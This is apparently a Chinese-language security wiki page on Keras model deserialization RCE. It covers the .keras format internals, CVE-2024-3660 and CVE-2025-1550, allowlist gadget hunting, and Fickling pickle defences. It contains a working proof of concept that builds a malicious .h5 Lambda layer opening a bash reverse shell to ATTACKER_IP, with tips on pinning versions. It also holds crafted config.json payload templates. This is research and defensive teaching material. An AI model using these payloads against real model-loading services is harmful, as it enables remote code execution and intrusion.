# <span class="translation-source-anchor" id="keras-model-deserialization-rce-and-gadget-hunting"></span>Keras 模型反序列化 RCE 与 Gadget 探索

{{#include ../banners/hacktricks-training.md}}

本页概述了针对 Keras 模型反序列化流程的实用利用技术，介绍原生 .keras 格式的内部结构和攻击面，并提供一套研究工具，帮助发现模型文件漏洞（MFV）和修复后的 gadget。

## <span class="translation-source-anchor" id="keras-model-format-internals"></span>.keras 模型格式内部结构

.keras 文件是一个 ZIP 存档，至少包含：<sup>[[1]](#references)</sup>
- metadata.json – 通用信息（例如 Keras 版本）
- config.json – 模型架构（主要攻击面）
- model.weights.h5 – HDF5 格式的权重

config.json 驱动递归反序列化：Keras 会导入模块、解析类/函数，并根据攻击者控制的字典重建层和对象。<sup>[[1]](#references)</sup>

Dense 层对象示例片段：

```json
{
  "module": "keras.layers",
  "class_name": "Dense",
  "config": {
    "units": 64,
    "activation": {
      "module": "keras.activations",
      "class_name": "relu"
    },
    "kernel_initializer": {
      "module": "keras.initializers",
      "class_name": "GlorotUniform"
    }
  }
}
```

反序列化会执行以下操作：<sup>[[1]](#references)</sup>
- 根据 module/class_name 键导入模块并解析符号
- 调用 from_config(...)，或使用攻击者控制的 kwargs 调用构造函数
- 递归处理嵌套对象（激活函数、初始化器、约束等）

历史上，这使得构造 config.json 的攻击者可以利用三个原语：<sup>[[1]](#references)</sup>
- 控制要导入的模块
- 控制要解析的类/函数
- 控制传递给构造函数/from_config 的 kwargs

## <span class="translation-source-anchor" id="cve-2024-3660--lambda-layer-bytecode-rce"></span>CVE-2024-3660 – Lambda 层字节码 RCE

根本原因：
- 旧版 Lambda 反序列化会根据攻击者控制的封送代码重建 Python 函数：`func_load()` 会对载荷进行 base64 解码，调用 `marshal.loads()`，并创建一个 `FunctionType`。生成的函数会在调用 Lambda 时运行，而受影响的 2.13 之前版本的加载器不会对旧版格式执行安全模式检查。<sup>[[3]](#references)[[16]](#references)[[17]](#references)[[18]](#references)</sup>

在原生 Keras v3 存档中，Lambda 函数表示为一个 `__lambda__` 对象，其 `code` 字段包含经过 base64 编码的封送代码：<sup>[[17]](#references)[[18]](#references)</sup>

```json
{
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "exploit_lambda",
    "function": {
      "class_name": "__lambda__",
      "config": {
        "code": "<base64(marshal.dumps(function.__code__))>",
        "defaults": null,
        "closure": null
      }
    }
  }
}
```

Mitigation:
- 对于原生 Keras v3 格式，Keras 默认强制启用 `safe_mode=True`。除非用户明确通过 `safe_mode=False` 选择退出，否则会阻止 `Lambda` 中序列化的 Python lambda；但这种保护对旧版格式的覆盖方式并不相同。<sup>[[1]](#references)[[16]](#references)[[17]](#references)</sup>

Notes:
- 旧版格式（较早的 HDF5 保存文件）或较旧的代码库可能不会执行现代检查，因此当受害者使用旧版加载器时，“降级”类攻击仍可能奏效。

## <span class="translation-source-anchor" id="cve-2025-1550--arbitrary-module-import-in-keras-30038x"></span>CVE-2025-1550 – Keras 3.0.0–3.8.x 中的任意模块导入

根本原因：
- `_retrieve_class_or_fn` 使用 `importlib.import_module(module)` 导入来自 `config.json` 的攻击者控制的模块字符串。
- 影响：精心构造的 `.keras` 存档可使 `Model.load_model()` 导入攻击者指定的 Python 模块和函数，并触发导入时副作用及使用攻击者控制的参数，即使设置了 `safe_mode=True` 也不例外。<sup>[[1]](#references)[[4]](#references)</sup>

利用思路：

```json
{
  "module": "maliciouspkg",
  "class_name": "Danger",
  "config": {"arg": "val"}
}
```

安全性改进（Keras ≥ 3.9）：<sup>[[1]](#references)[[2]](#references)</sup>
- 模块允许列表：仅允许导入官方生态系统中的模块：keras、keras_hub、keras_cv、keras_nlp
- 默认启用安全模式：safe_mode=True 会阻止加载不安全的 Lambda 序列化函数
- 基本类型检查：反序列化的对象必须符合预期类型

## <span class="translation-source-anchor" id="practical-exploitation-tensorflow-keras-hdf5-h5-lambda-rce"></span>实际利用：TensorFlow-Keras HDF5（.h5）Lambda 远程代码执行

旧版 TensorFlow-Keras 部署可能仍接受 HDF5 模型文件（`.h5`）。如果攻击者可以上传模型，而服务器随后会加载该模型或使用它进行推理，存在漏洞的加载器就可能反序列化一个包含攻击者控制的 Python 代码的 Lambda 层， 这些代码随后便可在应用程序的模型工作流中执行。<sup>[[3]](#references)[[7]](#references)[[16]](#references)</sup>

用于制作恶意 .h5 文件的最小化概念验证：当目标调用该模型时，其中的 Lambda 会执行反向 Shell：

```python
import tensorflow as tf

def exploit(x):
    import os
    os.system("bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1'")
    return x

m = tf.keras.Sequential()
m.add(tf.keras.layers.Input(shape=(64,)))
m.add(tf.keras.layers.Lambda(exploit))
m.compile()
m.save("exploit.h5")  # legacy HDF5 container
```

备注与可靠性提示：
- 触发点因文件格式和工作流而异；参考文章观察到载荷在预测期间执行了两次。应将副作用视为可能重复发生，并确保载荷具有幂等性。<sup>[[7]](#references)</sup>
- 版本固定：使受害目标的 TF/Keras/Python 版本保持一致，以避免序列化不匹配。例如，如果目标使用 TensorFlow 2.13.1，可在 Python 3.8 环境下构建制品。<sup>[[7]](#references)</sup>
- 快速复制环境：

```dockerfile
FROM python:3.8-slim
RUN pip install tensorflow-cpu==2.13.1
```

- 验证：使用 os.system("ping -c 1 YOUR_IP") 这类无害载荷，有助于在切换到反向 Shell 之前确认代码确已执行（例如，使用 tcpdump 观察 ICMP 流量）。<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="post-fix-gadget-surface-inside-allowlist"></span>修复后允许列表内的可利用组件攻击面

即使启用了 Keras 模块允许列表和安全模式，允许调用的函数仍可能产生副作用。例如，`keras.utils.get_file` 会下载 URL 内容并将其写入配置的缓存位置，因此可作为可利用组件进行分析。<sup>[[1]](#references)[[19]](#references)</sup>

候选 Lambda 配置（请在受控测试中验证调用签名）：

```json
{
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "dl",
    "function": {
      "module": "keras.utils",
      "class_name": "get_file",
      "config": null,
      "registered_name": null
    },
    "arguments": {
      "origin": "https://example.com/artifact.bin",
      "cache_dir": "/tmp/keras-cache"
    }
  }
}
```

重要限制：
- `Lambda.call()` 始终会将模型输入作为第一个位置参数传入，并将配置的 `arguments` 作为关键字参数传入。对于 `get_file`，该位置参数会填入 `fname`；张量与路径不匹配时，此候选项可能在下载前就失败，因此无法保证它是可用的利用载荷。<sup>[[1]](#references)[[16]](#references)[[19]](#references)</sup>

## <span class="translation-source-anchor" id="ml-pickle-import-allowlisting-for-aiml-models-fickling"></span>AI/ML 模型的 ML pickle 导入白名单（Fickling）

许多 AI/ML 模型格式（PyTorch `.pt`/`.pth`/`.ckpt`、joblib/scikit-learn 工件以及其他 Python 原生格式）都嵌入了 Python pickle 数据。上文提到的旧版 Keras Lambda 路径使用的是 marshal 序列化的函数字节码，因此属于另一种反序列化风险。Pickle 操作码可在反序列化期间调用攻击者控制的行为，包括篡改模型或远程代码执行（RCE）；简单的扫描器可能会漏掉新出现或未列入清单的危险导入。<sup>[[7]](#references)[[8]](#references)[[14]](#references)[[18]](#references)</sup>

一种实用的故障关闭防御措施是挂钩 Python 的 pickle 反序列化器，并且在 unpickling 期间仅允许经过审核的一组无害 ML 相关导入。Trail of Bits 的 Fickling 实现了这项策略，并提供一个精选的 ML 导入白名单，该名单基于数千个公开的 Hugging Face pickle 构建。<sup>[[8]](#references)[[13]](#references)</sup>

“安全”导入的安全模型（从研究与实践中提炼出的基本原则）：pickle 使用的导入符号必须同时满足以下条件：<sup>[[8]](#references)</sup>
- 不得执行代码或导致代码执行（不得包含编译后的代码对象、源代码对象、调用 shell、钩子等）
- 不得任意获取或设置属性或条目
- 不得从 pickle 虚拟机导入其他 Python 对象或获取其引用
- 不得触发任何二次反序列化器（例如 marshal、嵌套 pickle），即使是间接触发也不行

尽早在进程启动时启用 Fickling 的防护，以便检查框架执行的所有 pickle 加载操作（torch.load、joblib.load 等）：<sup>[[9]](#references)</sup>

```python
import fickling
# Sets global hooks on the stdlib pickle module
fickling.hook.activate_safe_ml_environment()
```

操作建议：
- 必要时可暂时禁用或重新启用这些钩子：<sup>[[9]](#references)</sup>

```python
fickling.hook.deactivate_safe_ml_environment()
# ... load fully trusted files only ...
fickling.hook.activate_safe_ml_environment()
```

- 如果某个已知安全的模型被拦截，请审核相关符号后，为你的环境扩展白名单：<sup>[[9]](#references)</sup>

```python
fickling.hook.activate_safe_ml_environment(also_allow=[
    "package.subpackage.safe_symbol",
    "another.safe.import",
])
```

- 如果需要更精细的控制，Fickling 还提供通用运行时防护：<sup>[[9]](#references)</sup>
  - 使用 fickling.always_check_safety() 对所有 pickle.load() 强制执行检查
  - 使用 fickling.check_safety(): 在指定作用域内强制执行检查
  - 使用 fickling.load(path) / fickling.is_likely_safe(path) 执行单次检查

- 尽可能优先使用非 pickle 模型格式（例如 SafeTensors）。<sup>[[15]](#references)</sup>如果必须接受 pickle，请以最低权限运行加载器，禁止其向外联网，并强制执行白名单。

这种以白名单为先的策略已证明能够阻止常见的 ML pickle 利用路径，同时保持较高的兼容性。在 ToB 的基准测试中，Fickling 检出了 100% 的合成恶意文件，并放行了来自热门 Hugging Face 仓库的约 99% 的干净文件。<sup>[[8]](#references)[[10]](#references)</sup>


## <span class="translation-source-anchor" id="researcher-toolkit"></span>研究人员工具包

1) 在允许的模块中系统化发现利用组件

枚举 keras、keras_nlp、keras_cv、keras_hub 中的候选可调用对象，并优先关注具有文件/网络/进程/环境副作用的对象。<sup>[[1]](#references)</sup>

<details>
<summary>枚举允许列表中的 Keras 模块里可能危险的可调用对象</summary>

```python
import importlib, inspect, pkgutil

ALLOWLIST = ["keras", "keras_nlp", "keras_cv", "keras_hub"]

seen = set()

def iter_modules(mod):
    if not hasattr(mod, "__path__"):
        return
    for m in pkgutil.walk_packages(mod.__path__, mod.__name__ + "."):
        yield m.name

candidates = []
for root in ALLOWLIST:
    try:
        r = importlib.import_module(root)
    except Exception:
        continue
    for name in iter_modules(r):
        if name in seen:
            continue
        seen.add(name)
        try:
            m = importlib.import_module(name)
        except Exception:
            continue
        for n, obj in inspect.getmembers(m):
            if inspect.isfunction(obj) or inspect.isclass(obj):
                sig = None
                try:
                    sig = str(inspect.signature(obj))
                except Exception:
                    pass
                doc = (inspect.getdoc(obj) or "").lower()
                text = f"{name}.{n} {sig} :: {doc}"
                # Heuristics: look for I/O or network-ish hints
                if any(x in doc for x in ["download", "file", "path", "open", "url", "http", "socket", "env", "process", "spawn", "exec"]):
                    candidates.append(text)

print("\n".join(sorted(candidates)[:200]))
```

</details>

2) 直接进行反序列化测试（无需 .keras 归档）

将精心构造的字典直接传入 Keras 反序列化器，了解其接受的参数并观察副作用。<sup>[[1]](#references)</sup>

```python
import keras

cfg = {
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "probe",
    "function": {
      "module": "keras.utils",
      "class_name": "get_file",
      "config": null,
      "registered_name": null
    },
    "arguments": {
      "origin": "https://example.com/x",
      "cache_dir": "/tmp/keras-cache"
    }
  }
}

layer = keras.saving.deserialize_keras_object(cfg, safe_mode=True)  # Observe behavior
```

3) 跨版本探测与格式测试

Keras 存在于多个代码库/时代中，具有不同的防护措施和格式：<sup>[[1]](#references)</sup>
- TensorFlow 内置 Keras：tensorflow/python/keras（旧版，计划删除）
- tf-keras：单独维护
- 多后端 Keras 3（官方版）：引入了原生 .keras 格式

在不同代码库和格式（.keras 与旧版 HDF5）中重复测试，以发现回归问题或缺失的防护措施。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [在 Keras 模型反序列化中寻找漏洞（huntr 博客）](https://blog.huntr.com/hunting-vulnerabilities-in-keras-model-deserialization)
- [2] [Keras PR #20751 – 为序列化添加检查](https://github.com/keras-team/keras/pull/20751)
- [3] [CVE-2024-3660 – Keras Lambda 反序列化远程代码执行](https://nvd.nist.gov/vuln/detail/CVE-2024-3660)
- [4] [CVE-2025-1550 – Keras 任意模块导入（≤ 3.8）](https://nvd.nist.gov/vuln/detail/CVE-2025-1550)
- [5] [huntr 报告 – 任意导入 #1](https://huntr.com/bounties/135d5dcd-f05f-439f-8d8f-b21fdf171f3e)
- [6] [huntr 报告 – 任意导入 #2](https://huntr.com/bounties/6fcca09c-8c98-4bc5-b32c-e883ab3e4ae3)
- [7] [HTB Artificial – TensorFlow .h5 Lambda 远程代码执行并提权至 root](https://0xdf.gitlab.io/2025/10/25/htb-artificial.html)
- [8] [Trail of Bits 博客 – Fickling 推出的新型 AI/ML pickle 文件扫描器](https://blog.trailofbits.com/2025/09/16/ficklings-new-ai/ml-pickle-file-scanner/)
- [9] [Fickling – 保护 AI/ML 环境（README）](https://github.com/trailofbits/fickling#securing-aiml-environments)
- [10] [Fickling pickle 扫描基准语料库](https://github.com/trailofbits/fickling/tree/master/pickle_scanning_benchmark)
- [11] [Picklescan](https://github.com/mmaitre314/picklescan)
- [12] [ModelScan](https://github.com/protectai/modelscan)
- [13] [model-unpickler](https://github.com/goeckslab/model-unpickler)
- [14] [Sleepy Pickle 攻击背景](https://blog.trailofbits.com/2024/06/11/exploiting-ml-models-with-pickle-file-attacks-part-1/)
- [15] [SafeTensors 项目](https://github.com/safetensors/safetensors)
- [16] [CERT/CC VU#253266 – Keras 2 Lambda 层允许任意代码注入](https://kb.cert.org/vuls/id/253266)
- [17] [Keras Lambda 层源代码（v3.10.0）](https://github.com/keras-team/keras/blob/v3.10.0/keras/src/layers/core/lambda_layer.py)
- [18] [Keras Python 实用工具源代码（v3.10.0）](https://github.com/keras-team/keras/blob/v3.10.0/keras/src/utils/python_utils.py)
- [19] [Keras `get_file` API](https://keras.io/api/utils/python_utils/#get_file-function)

{{#include ../banners/hacktricks-training.md}}
